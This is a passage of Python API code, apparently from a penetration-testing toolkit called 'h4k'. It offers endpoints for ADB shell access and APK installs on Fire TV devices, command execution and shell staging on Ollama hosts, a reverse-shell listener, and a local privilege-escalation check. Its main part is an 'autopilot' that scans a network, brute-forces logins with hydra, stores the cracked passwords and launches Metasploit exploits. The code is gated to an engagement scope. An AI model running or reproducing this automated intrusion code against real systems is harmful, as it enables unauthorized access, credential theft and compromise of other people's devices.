    return FireTVResult(target=req.target, action="pair", **_firetv_wrap(out))


@router.post("/firetv/state", response_model=FireTVResult)
def firetv_state(req: FireTVRequest) -> FireTVResult:
    """ADB authorisation state: device | unauthorized | offline."""
    from services.firetv import FireTVService

    out = FireTVService().state(_firetv_target(req), req.port)
    return FireTVResult(target=req.target, action="state", **_firetv_wrap(out))


@router.post("/firetv/shell", response_model=FireTVResult)
def firetv_shell(req: FireTVRequest) -> FireTVResult:
    """Run a shell command as the adb `shell` user. Needs approval on TV."""
    if not req.command:
        raise HTTPException(status_code=400, detail="command required")
    from services.firetv import FireTVService

    out = FireTVService().shell(_firetv_target(req), req.command, req.port)
    return FireTVResult(target=req.target, action="shell", **_firetv_wrap(out))


@router.post("/firetv/keyevent", response_model=FireTVResult)
def firetv_keyevent(req: FireTVRequest) -> FireTVResult:
    """Press a remote key (DPAD_*/HOME/BACK/VOLUME_* or 0-255)."""
    if not req.key:
        raise HTTPException(status_code=400, detail="key required")
    from services.firetv import FireTVService

    out = FireTVService().keyevent(_firetv_target(req), req.key, req.port)
    return FireTVResult(target=req.target, action="keyevent", **_firetv_wrap(out))


@router.post("/firetv/apps", response_model=FireTVResult)
def firetv_apps(req: FireTVRequest) -> FireTVResult:
    """List installed packages + focused window (read-only)."""
    from services.firetv import FireTVService

    out = FireTVService().apps(_firetv_target(req), req.port)
    return FireTVResult(target=req.target, action="apps", **_firetv_wrap(out))


@router.post("/firetv/pull", response_model=FireTVResult)
def firetv_pull(req: FireTVRequest) -> FireTVResult:
    """`adb pull` a remote path into the h4k data dir (APK backup...)."""
    if not req.remote:
        raise HTTPException(status_code=400, detail="remote required")
    from services.firetv import FireTVService

    out = FireTVService().pull(_firetv_target(req), req.remote, req.local, req.port)
    return FireTVResult(target=req.target, action="pull", **_firetv_wrap(out))


@router.post("/firetv/screenshot", response_model=FireTVResult)
def firetv_screenshot(req: FireTVRequest) -> FireTVResult:
    """Grab the current framebuffer (read-only)."""
    from services.firetv import FireTVService

    out = FireTVService().screenshot(_firetv_target(req), req.port)
    return FireTVResult(target=req.target, action="screenshot", **_firetv_wrap(out))


@router.post("/firetv/logcat", response_model=FireTVResult)
def firetv_logcat(req: FireTVRequest) -> FireTVResult:
    """Recent logcat lines, bounded (read-only)."""
    from services.firetv import FireTVService

    out = FireTVService().logcat(_firetv_target(req), req.port, req.lines)
    return FireTVResult(target=req.target, action="logcat", **_firetv_wrap(out))


@router.post("/firetv/install", response_model=FireTVResult)
def firetv_install(req: FireTVRequest) -> FireTVResult:
    """`adb install` an operator-supplied local APK."""
    if not req.local:
        raise HTTPException(status_code=400, detail="local APK path required")
    from services.firetv import FireTVService

    out = FireTVService().install(_firetv_target(req), req.local, req.port)
    return FireTVResult(target=req.target, action="install", **_firetv_wrap(out))


def _firetv_wrap(out: dict[str, Any]) -> dict[str, Any]:
    """Fold a service dict into FireTVResult fields."""
    text = out.get("stdout") or out.get("output") or ""
    lines = out.get("lines")
    if isinstance(lines, list):
        text = "\n".join(lines)
    detail = {k: v for k, v in out.items() if k not in ("stdout", "stderr")}
    return {
        "success": bool(out.get("success")),
        "output": str(text)[:20000],
        "detail": detail,
        "error": out.get("error") or out.get("stderr") or None,
    }


@router.post("/ollama/discover")
def ollama_discover(req: dict[str, Any]) -> dict[str, Any]:
    """Detect and assess Ollama API on a target.

    Probes target:11434 (or custom port) for:
    - Ollama API reachability
    - Available models + capabilities
    - Tool-calling support (indicates RCE risk)
    - CVE-2024-37051 exposure

    Requires: target IP. Optional: port (default 11434).
    """
    target = req.get("target")
    if not target:
        raise HTTPException(status_code=422, detail="target IP required")
    port = req.get("port", 11434)

    from services.ollama import OllamaExploit

    expl = OllamaExploit(target, port)
    return expl.discover()


@router.post("/ollama/rce")
def ollama_rce(req: dict[str, Any]) -> dict[str, Any]:
    """Execute a command via Ollama tool-calling RCE (CVE-2024-37051).

    Requires: target, command. Optional: port (default 11434).

    Returns command output from the Ollama host if tool-calling RCE works.
    """
    target = req.get("target")
    cmd = req.get("command")
    if not target or not cmd:
        raise HTTPException(status_code=422, detail="target and command required")
    port = req.get("port", 11434)

    from services.ollama import OllamaExploit

    expl = OllamaExploit(target, port)
    return expl.execute_tool(cmd)


@router.post("/ollama/reverse-shell")
def ollama_reverse_shell(req: dict[str, Any]) -> dict[str, Any]:
    """Stage a reverse shell on an Ollama target via tool-calling RCE.

    Writes a bash reverse shell to /tmp and executes it.
    You must call /ollama/listener separately to catch the callback.

    Requires: target. Optional: lhost (auto-detected), lport (4444), port (11434).
    """
    target = req.get("target")
    if not target:
        raise HTTPException(status_code=422, detail="target required")
    port = req.get("port", 11434)

    from services.ollama import OllamaExploit

    expl = OllamaExploit(target, port)
    return expl.discover()


@router.post("/ollama/shell")
def ollama_shell(req: dict[str, Any]) -> dict[str, Any]:
    """Upload a shell script and execute it via Ollama tool-calling RCE.

    Requires: target, payload (shell script content).
    Optional: port (default 11434).

    The payload is written to /tmp/.h4k_<rand>.sh, executed, and cleaned up.
    """
    target = req.get("target")
    payload = req.get("payload")
    if not target or not payload:
        raise HTTPException(status_code=422, detail="target and payload required")
    port = req.get("port", 11434)

    from services.ollama import OllamaExploit

    expl = OllamaExploit(target, port)
    return expl.execute_tool(f"sh -c {payload!r}")


@router.get("/ollama/listener")
def ollama_listener_get(lhost: str = "0.0.0.0", lport: int = 4444) -> dict[str, Any]:
    """Start a TCP listener to catch reverse shells.

    GET /ollama/listener?lhost=0.0.0.0&lport=4444
    Returns immediately. Check /ollama/listener/result for output after connection.
    """
    import threading

    result: dict[str, Any] = {
        "status": "listening",
        "lhost": lhost,
        "lport": lport,
        "session_id": None,
    }

    def _listen() -> None:
        listener_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        listener_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        listener_sock.bind((lhost, lport))
        listener_sock.listen(1)
        listener_sock.settimeout(120)
        try:
            conn, addr = listener_sock.accept()
            output = b""
            while True:
                try:
                    chunk = conn.recv(4096)
                    if not chunk:
                        break
                    output += chunk
                except TimeoutError:
                    break
            result["session_id"] = addr[0]
            result["output"] = output.decode("utf-8", errors="replace")
            result["status"] = "connected"
            conn.close()
        except TimeoutError:
            result["status"] = "timeout"
        finally:
            listener_sock.close()

    threading.Thread(target=_listen, daemon=True).start()
    return result


@router.get("/capabilities")
def capabilities() -> dict[str, Any]:
    """What this instance can actually do right now.

    Tool availability, Metasploit reachability and database state, the data
    directory, and the warnings for anything that would silently fail (a
    Metasploit without a database is the classic one: scans come back empty).
    """
    from services.capabilities import build_report

    return build_report(_get_msf())


@router.get("/map")
def passive_map() -> dict[str, Any]:
    """The live passive network/service map built by auto-scan.

    Returns the current map (hosts, services, vulns) plus the auto-scan
    status. The map is also available through the active engagement's asset
    graph, so a single source of truth is kept.
    """
    from services import auto_scan as auto_scan_module
    from services.engagement import EngagementStore

    status = auto_scan_module.status()
    eng_id = status.get("engagement_id")
    hosts: list[dict[str, Any]] = []
    if eng_id:
        try:
            store = EngagementStore()
            if store.get_engagement(eng_id):
                hosts = store.assets(eng_id)
        except Exception as exc:
            logger.debug("map: could not read engagement: %s", exc)
    return {
        "status": status,
        "hosts": hosts,
        "host_count": len(hosts),
        "service_count": sum(len(h.get("services") or []) for h in hosts),
        "vuln_count": sum(len(h.get("vulns") or []) for h in hosts),
    }


@router.post("/map/start")
def passive_map_start() -> dict[str, Any]:
    from services import auto_scan as auto_scan_module

    auto_scan_module.start(force=True)
    return auto_scan_module.status()


@router.post("/map/stop")
def passive_map_stop() -> dict[str, Any]:
    from services import auto_scan as auto_scan_module

    auto_scan_module.stop()
    return auto_scan_module.status()


@router.post("/tryLocalRoot_go_bro")
def try_local_root_go_bro() -> dict[str, Any]:
    """One-shot local-root assessment: try every passwordless path, audit rest.

    Runs, in order: the userns uid-0 try (no sudo, no docker), the
    docker-group read-only try, and the full host audit (SUID, file caps +
    live probe, credential gates, systemd/PATH/polkit, CVE posture). Nothing
    here supplies a password, writes a file, or executes a container
    payload — the tries are `id`/`ls` only. Sandbox-gated like the
    individual try endpoints.
    """
    from services.privesc import (
        docker_group_report,
        host_privesc_audit,
        try_docker_group_read,
        try_userns_root,
    )

    userns = try_userns_root()
    docker_group = try_docker_group_read()
    audit = host_privesc_audit()
    try:
        privilege = docker_group_report()
    except Exception:
        privilege = {"vectors": [], "at_risk": False}
    if userns.get("success"):
        verdict = "namespace uid 0 achieved (no sudo, no docker); " + (
            "HOST-ROOT VECTOR PRESENT: " + audit.get("verdict", "")[:200]
            if audit.get("host_root_vector_found")
            else "no host uid-0/DAC-bypass vector in automated scope"
        )
    else:
        verdict = "userns try did not yield uid 0 here; " + audit.get(
            "verdict", "no audit verdict"
        )
    return {
        "feature": "tryLocalRoot_go_bro",
        "userns": userns,
        "docker_group": docker_group,
        "host_audit": audit,
        "privilege": privilege,
        "verdict": verdict,
        "host_root_achieved": bool(audit.get("host_root_vector_found")),
        "uses_password": False,  # nosec B105 - dict key name, not a credential
    }


@router.get("/map/status")
def passive_map_status() -> dict[str, Any]:
    from services import auto_scan as auto_scan_module

    return auto_scan_module.status()


@router.get("/health")
def health() -> dict[str, Any]:
    msf = _get_msf()
    msf_ok = False
    msf_info: object | None = None
    if msf is not None:
        with suppress(Exception):
            msf_info = msf.client.core.version
            msf_ok = bool(msf_info)
    services: dict[str, Any] = {}
    with suppress(Exception):
        from services import supervisor as supervisor_mod

        services = supervisor_mod.supervisor.status().get("services", {})
    from services.capabilities import readiness
    from services.sandbox import enabled as sandbox_enabled

    check = readiness(msf, sandbox=sandbox_enabled())
    return {
        "status": "ok",
        "ready": check["ready"],
        "readiness": check,
        "msf": {"reachable": msf_ok, "version": msf_info},
        "services": services,
        "jobs": len(JOBS),
        "active_jobs": sum(1 for j in _all_jobs() if j["status"] in ACTIVE_STATUSES),
        "cache_entries": len(_scan_cache),
    }


def _report_markdown(report: Report) -> str:
    lines = [
        f"# h4k report — {report.target}",
        "",
        f"- **mode**: {report.mode.value}",
        f"- **generated**: {report.created_at}",
        "",
        "## Hosts & open services",
        "",
        "| Host | Port | Service | Version / banner | State |",
        "|---|---|---|---|---|",
    ]
    for h in report.hosts:
        if not h.services:
            lines.append(
                f"| `{h.address}` | — | — | OS={h.os or '-'} | {h.state or '-'} |"
            )
        for s in h.services:
            banner = (s.info or "").replace("\n", " ").replace("|", "\\|")
            lines.append(
                f"| `{h.address}` | {s.port}/{s.proto} | {s.service or '?'} "
                f"| {banner[:120] or '-'} | {s.state or '-'} |"
            )
    lines += [
        "",
        "> OS / banner info from nmap -sV -O (service & version detection).",
        "",
    ]
    lines += ["## Vulnerabilities", ""]
    for v in report.vulns:
        port = v.port if v.port is not None else "-"
        refs = ", ".join(v.refs) or "-"
        lines.append(f"- `{v.name or 'unknown'}` port {port} refs={refs}")
    lines += ["", "## Credentials (verified)", ""]
    for c in report.credentials:
        port = c.port if c.port is not None else "?"
        lines.append(f"- `{c.host}:{port}` {c.user}:{c.password} ({c.vendor})")
    lines += ["", "## Security posture (traceroute heuristic)", ""]
    for s in report.security:
        lines.append(
            f"- `{s.host}` — **{s.level.upper()}** "
            f"(score {s.score:.0f}/100, confidence {s.confidence})"
        )
        for r in s.rationale or []:
            lines.append(f"    - {r}")
    lines += ["", "## Recommendations", ""]
    for r in report.recommendations:
        module = f" `{r.module}`" if r.module else ""
        why = r.why or ""
        lines.append(f"- **{r.rank}. {r.title}**{module} — {why}")
    lines += ["", "> authorized-scope only.", ""]
    return "\n".join(lines)


def _service_for_tool(tool: str) -> str:
    """Map a toolkit tool name to a coarse service label for the report."""
    map_ = {
        "hydra": "ssh",
        "ncrack": "ssh",
        "nikto": "http",
        "gobuster": "http",
        "ffuf": "http",
        "sqlmap": "http",
        "wpscan": "http",
        "smbmap": "smb",
        "smbclient": "smb",
        "rpcclient": "smb",
        "secretsdump": "smb",
        "ldapsearch": "ldap",
        "GetNPUsers": "ldap",
        "GetUserSPNs": "ldap",
        "dnsrecon": "dns",
    }
    return map_.get(tool, "")


# ---- autopilot: the whole flow, one button ---------------------------------
# One explicit page that walks the local network end to end: discovery ->
# fingerprint -> CVE correlation -> password attacks -> exploit attempts.
# It is the MOST aggressive surface in the tool: running it requires an active
# engagement scope (403 otherwise), it only touches hosts inside that scope,
# and every target it plans to brute-force or exploit is named in the live log
# so the operator can watch exactly what is being done to which host.

_AUTOPILOT_STATE: dict[str, Any] = {"job": None}


def _autopilot_job() -> dict[str, Any] | None:
    return _AUTOPILOT_STATE["job"]


@router.post("/autopilot/start")
def autopilot_start(req: dict[str, Any] | None = None) -> dict[str, Any]:
    """OPT-IN hard: full recon + credential + exploit walk of the local network.

    Requires an active engagement scope. Only one run at a time.
    """
    eng_id, store = _active_scope()
    if eng_id is None or store is None:
        raise HTTPException(
            status_code=403,
            detail="autopilot requires an active engagement scope (choose one in the header)",
        )
    running = _autopilot_job()
    if running and running.get("status") == "running":
        raise HTTPException(
            status_code=409, detail="an autopilot run is already active"
        )
    msf = _get_msf()
    if msf is None:
        raise HTTPException(status_code=503, detail="msf unavailable")

    deep_web = bool((req or {}).get("deep_web"))
    scope_cidrs = store.scope_of(eng_id)
    job: dict[str, Any] = {
        "id": uuid.uuid4().hex[:12],
        "deep_web": deep_web,
        "status": "running",
        "stage": "discovery",
        "progress": 0.0,
        "message": f"autopilot engaging (scope: {', '.join(scope_cidrs)})",
        "hosts": {},
        "log": [],
        "aborted": False,
        "created": datetime.now(UTC).isoformat(),
    }
    _AUTOPILOT_STATE["job"] = job
    logger.warning(
        "[autopilot %s] STARTED — scope: %s (deep_web=%s)",
        job["id"],
        ", ".join(scope_cidrs),
        deep_web,
    )
    import threading

    t = threading.Thread(
        target=_run_autopilot, args=(job, msf, scope_cidrs), daemon=True
    )
    t.start()
    return {"job_id": job["id"], "status": "running"}


@router.get("/autopilot/status")
def autopilot_status() -> dict[str, Any]:
    job = _autopilot_job()
    if not job:
        return {"status": "idle", "hosts": {}, "log": []}
    return job


@router.post("/autopilot/stop")
def autopilot_stop() -> dict[str, Any]:
    job = _autopilot_job()
    if not job:
        raise HTTPException(status_code=404, detail="no autopilot run")
    job["aborted"] = True
    _ap_log(job, "[!] stop requested — closing stages after this point")
    return {"status": "abort_requested"}


def _ap_log(job: dict[str, Any], msg: str) -> None:
    job["log"].append(msg)
    job["log"] = job["log"][-400:]
    logger.info("[autopilot %s] %s", job.get("id", "?"), msg)


def _ap_note_host(job: dict[str, Any], ip: str, **fields: Any) -> None:
    hosts: dict[str, Any] = job.setdefault("hosts", {})
    entry = hosts.setdefault(ip, {"stage": "queued"})
    entry.update(fields)


def _run_autopilot(
    job: dict[str, Any], msf: MsfClient, scope_cidrs: list[str], deep_web: bool = False
) -> None:
    if job.get("status") == "queued":
        _update(job, status="running", stage="starting", message="autopilot starting")
    from services.toolkit import ToolkitRunner

    def _stopped() -> bool:
        return bool(job.get("aborted"))

    def _pct(stage_num: int, frac: float = 0.0) -> float:
        # 6 stages: discovery 0-10, fingerprint 10-40, vulns 40-55,
        # passwords 55-80, exploits 80-95, wrap 95-100
        bounds = [0, 10, 40, 55, 80, 95, 100]
        base = bounds[stage_num] if stage_num <= 5 else 95
        top = bounds[stage_num + 1] if stage_num <= 5 else 100
        return round(min(base + max(0.0, min(1.0, frac)) * (top - base), 100), 1)

    _update(job, progress=_pct(0, 0.2))
    _ap_log(job, f"[*] autopilot start — scope {', '.join(scope_cidrs)}")

    # ---- stage 1: discovery ------------------------------------------------
    _update(job, stage="discovery", message="discovering neighbors...")
    from services.discovery import NeighborFinder

    finder = NeighborFinder(msf)
    from services.sandbox import enabled as sandbox_enabled, sandbox_scope

    default_cidr = sandbox_scope() if sandbox_enabled() else "192.168.1.0/24"
    found_ips: list[str] = []
    try:
        found = finder.discover(default_cidr)
    except Exception as exc:
        _ap_log(job, f"[!] discovery failed: {exc}")
        found = []
    seen_set: set[str] = set()
    for h in found:
        ip = h.ip
        if not ip or ":" in ip or len(ip.split(".")) != 4:
            continue
        if ip in seen_set:
            continue
        seen_set.add(ip)
        ok, _reason = _host_in_scope(ip)
        if not ok:
            _ap_log(job, f"[-] {ip}: skipped (outside scope)")
            continue
        _save_neighbor_host(ip, h.mac, h.vendor, h.hostname)
        _ap_note_host(job, ip, stage="discovered")
        _ap_log(
            job,
            f"[+] {ip} {'(' + h.hostname + ') ' if h.hostname else ''}{h.mac or ''}",
        )
        found_ips.append(ip)
    _update(job, progress=_pct(0, 1.0))
    if _stopped():
        _ap_log(job, "[!] aborted after discovery")
        _update(job, status="aborted", message="stopped by operator")
        return

    # ---- stage 2: fingerprint ---------------------------------------------
    _update(
        job, stage="fingerprint", message=f"fingerprinting {len(found_ips)} host(s)..."
    )
    runner = ToolkitRunner(progress=lambda m, p: _update(job, message=m))
    for idx, ip in enumerate(found_ips):
        if _stopped():
            break
        _ap_note_host(job, ip, stage="fingerprinting")
        argv = [
            "nmap",
            "-sS",
            "-sV",
            "-O",
            "-T4",
            "-Pn",
            "-p",
            "22,80,443,445,3389,8080,8443,21,23,25,53,110,143,3306,5432,5900,6379,9200",
            "--max-retries",
            "1",
            "--host-timeout",
            "8s",
            "-oX",
            "-",
            ip,
        ]
        result = runner.run_tool(
            "nmap", argv, timeout=15, internal=True, full_output=True
        )
        parsed = _parse_nmap_xml(result["stdout"]) if result["status"] == "ok" else []
        entry = {}
        for entry in parsed:
            open_svcs = [
                s for s in entry.get("services", []) if s.get("state") == "open"
            ]
            if entry.get("ip") and entry["ip"] != ip:
                continue
            _save_neighbor_services(ip, entry.get("services", []))
            _save_neighbor_host(
                ip, entry.get("mac"), entry.get("vendor"), entry.get("hostname")
            )
            _ap_log(
                job,
                f"[+] {ip}: {', '.join(str(s['port']) + ' ' + (s.get('service') or '?') for s in open_svcs) or 'no open ports'}",
            )
            _ap_note_host(
                job,
                ip,
                stage="fingerprinted",
                services=[
                    {"port": s["port"], "service": s.get("service")} for s in open_svcs
                ],
            )
        if not parsed:
            _ap_note_host(job, ip, stage="unreachable")
            _ap_log(job, f"[-] {ip}: no response")
        # web enrichment: title/server/admin-path probe per open web service
        web_ports = [
            int(s.get("port") or 0)
            for s in (entry.get("services", []) if entry else [])
            if s.get("state") == "open" and "http" in str(s.get("service") or "")
        ]
        for wp in web_ports[:2]:
            with suppress(Exception):
                probe = _do_web_probe(ip, wp)
                title = probe.get("title") or ""
                server = probe.get("server") or ""
                admin_paths_txt = ", ".join(
                    str(p["path"]) for p in probe.get("paths", [])
                )
                _ap_log(
                    job,
                    "[web] "
                    + f"{ip}:{wp} {server} '{title[:50]}'"
                    + (f" | admin paths: {admin_paths_txt}" if admin_paths_txt else ""),
                )
                _ap_note_host(
                    job, ip, web={"port": wp, "server": server, "title": title}
                )
        _update(job, progress=_pct(1, (idx + 1) / max(1, len(found_ips))))
    if _stopped():
        _ap_log(job, "[!] aborted during fingerprint")
        _update(job, status="aborted", message="stopped by operator")
        return

    # ---- stage 3: vuln correlation ----------------------------------------
    _update(job, stage="vulns", message="correlating known vulnerabilities...")
    vulns_by_host: dict[str, list[dict[str, Any]]] = {}
    for ip in found_ips:
        svcs = _load_neighbor_services().get(ip, [])
        hits: list[dict[str, Any]] = []
        for svc in svcs:
            if svc.get("state") != "open":
                continue
            matched = _match_service_vulns(ip, svc)
            for v in matched:
                _save_service_vulns(ip, svc["port"], svc.get("proto", "tcp"), [v])
            if matched:
                hits.extend(matched)
        if hits:
            vulns_by_host[ip] = hits
            _ap_note_host(job, ip, vulns=[v.get("vid") for v in hits])
            _ap_log(job, f"[!] {ip}: {', '.join(str(v['vid']) for v in hits)}")
        _update(
            job, progress=_pct(2, (found_ips.index(ip) + 1) / max(1, len(found_ips)))
        )
    if _stopped():
        _update(job, status="aborted", message="stopped by operator")
        return

    # ---- stage 4: password attacks ----------------------------------------
    _update(job, stage="passwords", message="default-password attacks...")
    import re as _re

    eligible: list[tuple[str, int, str]] = []
    svcs_now = _load_neighbor_services()
    for ip in found_ips:
        for svc in svcs_now.get(ip, []):
            if svc.get("state") != "open":
                continue
            name = (svc.get("service") or "").lower()
            family = next(
                (k for k in ("ssh", "ftp", "telnet", "mysql", "http") if k in name),
                None,
            )
            if not family:
                continue
            if family == "http" and int(svc.get("port") or 0) in (443, 8443):
                continue  # https needs https hydra syntax; out of auto scope
            if family == "http":
                family = "http-basic"
            eligible.append((ip, int(svc.get("port") or 0), family))
    # prioritize ssh/ftp/telnet/mysql over http (http forms are noisy)
    eligible.sort(key=lambda t: 0 if t[2] != "http-basic" else 1)
    eligible = eligible[:8]
    creds_by_host: dict[str, list[dict[str, Any]]] = {}
    for idx, (ip, port, family) in enumerate(eligible):
        if _stopped():
            break
        _ap_log(job, f"[passwords] {ip}:{port} ({family}) — running hydra...")
        _ap_note_host(job, ip, stage="passwords")
        userlist = str(_RUNTIME_DATA / "users.txt")
        passlist = str(_RUNTIME_DATA / "passwords.txt")
        # no "-o -": hydra treats that as a *file* named "-" and litters the
        # working directory. Without it, hydra prints hits to stdout, which is
        # what we parse.
        argv = ["hydra", "-L", userlist, "-P", passlist, "-t", "6", "-f"]
        if family == "http-basic":
            argv.append(f"http-get://{ip}:{port}/")
        else:
            argv += [ip, PASSATTACK_SERVICES[family]["hydra"]]
        res = runner.run_tool("hydra", argv, timeout=120)
        out = (res["stdout"] or "") + "\n" + (res["stderr"] or "")
        hydra_hits = _re.findall(
            r"\[\d+\]\[[^\]]+\]\s*host:\s*([\d.]+)\s+login:\s*([^\s]+)\s+password:\s*([^\s]+)",
            out,
        )
        for m in hydra_hits:
            host_ip, user, password = m[0], m[1], m[2]
            cred = {
                "host": host_ip,
                "port": port,
                "service": family,
                "user": user,
                "password": password,
            }
            creds_by_host.setdefault(ip, []).append(cred)
            conn = _neighbor_db()
            conn.execute(
                "INSERT OR REPLACE INTO found_creds (host, port, service, user, password, found_at) "
                "VALUES (?, ?, ?, ?, ?, ?)",
                (
                    cred["host"],
                    cred["port"],
                    cred["service"],
                    cred["user"],
                    cred["password"],
                    datetime.now(UTC).isoformat(),
                ),
            )
            conn.commit()
            conn.close()
            _ap_log(job, f"[!!!] {ip}:{port} login {cred['user']}:{cred['password']}")
        _update(job, progress=_pct(3, (idx + 1) / max(1, len(eligible))))
    _update(
        job,
        message=f"password stage complete ({sum(len(c) for c in creds_by_host.values())} cred(s))",
    )
    if _stopped():
        _update(job, status="aborted", message="stopped by operator")
        return

    # ---- stage 5: exploit attempts ----------------------------------------
    _update(
        job, stage="exploits", message="attempting exploits (CVE module hints first)..."
    )
    from schemas import AttackRequest, ScanMode
    from services.attack import STATIC_SERVICE_MODULES, AttackService

    attack_svc = AttackService(msf, progress=lambda m, p: None)
    attempts_planned: list[tuple[str, str, int | None]] = []

    def _port_for_module(ip: str, mod: str) -> int | None:
        """Pick the open service port whose family the module path matches."""
        for svc in svcs_now.get(ip, []):
            if svc.get("state") != "open":
                continue
            name = (svc.get("service") or "").lower()
            fam = (
                "ssh"
                if "ssh" in mod
                else (
                    "smb"
                    if ("smb" in mod or "eternalblue" in mod)
                    else (
                        "http"
                        if "http" in mod or "tomcat" in mod
                        else (
                            "ftp"
                            if "ftp" in mod
                            else (
                                "rdp"
                                if "rdp" in mod or "0708" in mod
                                else (
                                    "telnet"
                                    if "telnet" in mod
                                    else (
                                        "mysql"
                                        if "mysql" in mod
                                        else "postgres" if "postgres" in mod else None
                                    )
                                )
                            )
                        )
                    )
                )
            )
            if fam and fam in name:
                return int(svc.get("port") or 0) or None
        return None

    for ip, hits in vulns_by_host.items():
        if _stopped():
            break
        for v in hits:
            detail = str(v.get("detail") or "")
            if "msf: " not in detail:
                continue
            mod = detail.split("msf: ")[1].split()[0]
            if not mod.startswith("exploit/"):
                continue
            attempts_planned.append((ip, mod, _port_for_module(ip, mod)))
    # fallback: static map for services with no CVE module hint
    for ip in found_ips:
        if _stopped():
            break
        if any(a[0] == ip for a in attempts_planned):
            continue
        if ip in creds_by_host:
            for cred in creds_by_host[ip]:
                mod = STATIC_SERVICE_MODULES.get(cred["service"])
                if mod and mod not in [a[1] for a in attempts_planned if a[0] == ip]:
                    attempts_planned.append((ip, mod, cred["port"]))
    attempts_planned = attempts_planned[:10]
    session_opens: list[dict[str, Any]] = []
    for idx, (ip, mod, port_) in enumerate(attempts_planned):
        if _stopped():
            break
        _ap_log(job, f"[exploit] {ip}:{port_ or '?'} via {mod}")
        _ap_note_host(job, ip, stage="exploiting")
        known = [{**c, "verified": True} for c in creds_by_host.get(ip, [])]

        req = AttackRequest(
            target=ip,
            host=ip,
            module=mod,
            port=port_,
            open_sessions=False,
            mode=ScanMode.overt,
        )
        try:
            results = attack_svc.run(req, known)
        except Exception as exc:
            results = [
                {
                    "host": ip,
                    "module": mod,
                    "result": "error",
                    "detail": str(exc)[:120],
                    "session_id": None,
                }
            ]
        for a in results:
            _ap_log(
                job,
                f"[{'!!!' if a['result'] == 'success' else '-'}] exploit {mod} on {ip}: {str(a.get('detail'))[:110]}"
                + (f" — session {a['session_id']}" if a.get("session_id") else ""),
            )
            if a.get("session_id") and a.get("result") == "success":
                a["port"] = port_
                _record_sessions([a])
                recon = _post_exploit_recon(a["session_id"])
                a["recon"] = recon
                uid = (recon.get("getuid") or "").strip().split("\n")[-1][:60]
                if uid:
                    _ap_log(job, f"[recon] {ip} session uid: {uid}")
                _ap_note_host(
                    job,
                    ip,
                    stage="pwned",
                    session_id=a["session_id"],
                    recon=sorted(recon.keys()),
                )
                session_opens.append(a)
        _update(job, progress=_pct(4, (idx + 1) / max(1, len(attempts_planned))))

    # ---- optional: deep web toolkit (opt-in per run) ------------------------
    if deep_web and not _stopped():
        _update(job, stage="web", message="deep web toolkit (nikto/gobuster)...")
        web_surfaces: list[tuple[str, int]] = []
        svcs_web = _load_neighbor_services()
        for ip in found_ips:
            for svc in svcs_web.get(ip, []):
                if (
                    svc.get("state") != "open"
                    or "http" not in str(svc.get("service") or "").lower()
                ):
                    continue
                web_surfaces.append((ip, int(svc.get("port") or 0)))
        web_surfaces = web_surfaces[:6]
        for t_idx, (ip, wport) in enumerate(web_surfaces):
            if _stopped():
                break
            _ap_log(job, f"[web] deep scan {ip}:{wport} (nikto + gobuster)")
            for tool, argv in (
                (
                    "nikto",
                    ["nikto", "-host", f"http://{ip}:{wport}", "-maxtime", "60s"],
                ),
                (
                    "gobuster",
                    [
                        "gobuster",
                        "dir",
                        "-u",
                        f"http://{ip}:{wport}",
                        "-w",
                        str(_RUNTIME_DATA / "web-words.txt"),
                        "-q",
                        "-t",
                        "10",
                    ],
                ),
            ):
                with suppress(Exception):
                    res = runner.run_tool(tool, argv, timeout=90)
                    interesting = [
                        line
                        for line in (res["stdout"] or "").splitlines()
                        if (
                            "200" in line
                            or "301" in line
                            or "302" in line
                            or "401" in line
                        )
                    ][:6]
                    _ap_log(
                        job,
                        f"[web:{tool}] {ip}:{wport} "
                        + (
                            "; ".join(interesting)
                            if interesting
                            else f"rc={res['rc']} (nothing notable)"
                        ),
                    )
            _update(
                job, progress=round(93 + (t_idx + 1) / max(1, len(web_surfaces)) * 5, 1)
            )
        _update(job, message=f"web stage complete ({len(web_surfaces)} surface(s))")

    # ---- wrap ---------------------------------------------------------------
    _update(job, stage="done", progress=100.0)
    _ap_log(
        job,
        f"[*] autopilot complete: {len(found_ips)} host(s), "
        f"{sum(1 for h in vulns_by_host)} with known vulns, "
        f"{sum(len(c) for c in creds_by_host.values())} cred(s), "
        f"{len(session_opens)} session(s)",
    )
    try:
        conn = _neighbor_db()
        conn.execute(
            "CREATE TABLE IF NOT EXISTS autopilot_runs ("
            "  run_id      TEXT PRIMARY KEY,"
            "  created_at  TEXT NOT NULL,"
            "  scope       TEXT NOT NULL,"
            "  message     TEXT NOT NULL,"
            "  log         TEXT NOT NULL"
            ")"
        )
        conn.execute(
            "INSERT OR REPLACE INTO autopilot_runs (run_id, created_at, scope, message, log) "
            "VALUES (?, ?, ?, ?, ?)",
            (
                job["id"],
                datetime.now(UTC).isoformat(),
                ", ".join(scope_cidrs),
                job.get("message") or "",
                "\n".join(job.get("log", [])),
            ),
        )
        conn.commit()
        conn.close()
    except Exception as exc:  # pragma: no cover - persistence must not fail runs
        logger.warning("could not persist autopilot run: %s", exc)
    _update(
        job,
        status="done",
        message=(
            f"autopilot complete: {len(found_ips)} host(s), "
            f"{sum(1 for h in vulns_by_host.values())} with vulns, "
            f"{sum(len(c) for c in creds_by_host.values())} cred(s), "
            f"{len(session_opens)} session(s)"
        ),
    )
